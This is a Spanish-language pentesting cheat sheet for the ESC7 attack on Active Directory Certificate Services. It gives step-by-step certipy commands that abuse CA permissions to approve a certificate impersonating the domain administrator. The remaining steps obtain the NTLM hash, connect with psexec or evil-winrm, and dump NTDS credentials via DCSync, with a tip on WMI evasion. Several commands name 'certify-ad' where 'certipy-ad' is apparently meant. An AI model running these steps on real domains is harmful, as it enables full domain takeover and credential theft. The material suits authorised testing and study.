# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC7 

# ESC7 - Vulnerable Certificate Authority Access Control

## ¿Por qué funciona?

* La CA tiene sus propios permisos, independientes de los templates → **ManageCA** (CA Administrator) y **ManageCertificates** (Certificate Officer)
* **ManageCA** → modificar la configuración de la CA: agregarnos como officer, **habilitar templates** (ej. `SubCA`), activar `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6)
* **ManageCertificates** → **aprobar peticiones pendientes o denegadas** → saltarnos Manager Approval y Enrollment Rights
* Camino típico: pedir certificado en `SubCA` (permite SAN, pero solo DA/EA pueden inscribirse) → la petición se **deniega** pero se guarda → la aprobamos con ManageCertificates → la descargamos

! Con ManageCA podemos darnos ManageCertificates → con ManageCA basta
! Guardar la **llave privada** cuando la petición falla → se necesita para usar el certificado después

---

El usuario tiene permisos administrativos sobre la CA (ManageCA o ManageCertificates). Puede modificar la configuración de la CA o aprobar peticiones de certificados que normalmente serían rechazadas.

Requisitos (al menos uno):
* **ManageCA** (CA Administrator) → modificar configuración, officers y templates publicados
* **ManageCertificates** (Certificate Manager / Officer) → aprobar o emitir peticiones pendientes/denegadas

Para el camino con SubCA:
* Template **SubCA** habilitado en la CA (o habilitarlo con ManageCA)
* **ManageCertificates** para aprobar la petición denegada

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)
	- Enabled = FALSE   # Quiere decir que la plantilla no esta publicada 
	- ManageCertificates = Domain.corp\user
```
## ESC 7: Forma 1 

```bash 
Paso 1:
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -stdout | grep -B 20 "Requires Manager Approval.*: True"
# Buscar la plantilla si no esta publicada pero que requiera la aprobación:
	Enrollee Supplies Subject: True 
	Requires Manager Approval: True 

Paso 2:
# Hacer la solicitud 
❯ certify-ad req -u 'user@Domain.corp' -p 'P@$$w0rd123!' -ca 'CA_Name' -template 'User' -upn 'administrator@Domain.corp' -dc-ip IP_DC -target Target_Server_Name

	# template = La plantilla que no esta publicada y que tiene la vulnerabilidad 

NOTA: 
	- Se obtiene el 'ID_Number' de la solicitud para despues aprobarla
```

```bash 
Paso 3:
# Aprobar la solicitud 
❯ certify-ad ca -u 'user@Domain.corp' -p 'P@$$w0rd123!' -ca 'CA_Name' -issue-request ID_Number -dc-ip IP_DC -target Target_Server_Name 

Paso 4:
# Solicitar el certificado 
❯ certify-ad req -u 'user@Domain.corp' -p 'P@$$w0rd123!' -ca 'CA_Name' -retrieve ID_Number -dc-ip IP_DC -target Target_Server_Name 
```

```bash 
Paso 5:
# Autenticarse usando el certificado obtenido un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -dc-ip IP_DC

Paso 6:
# Conectarse al server como Administrator 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff

# DCSync 
❯ nxc smb IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff --ntds 


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```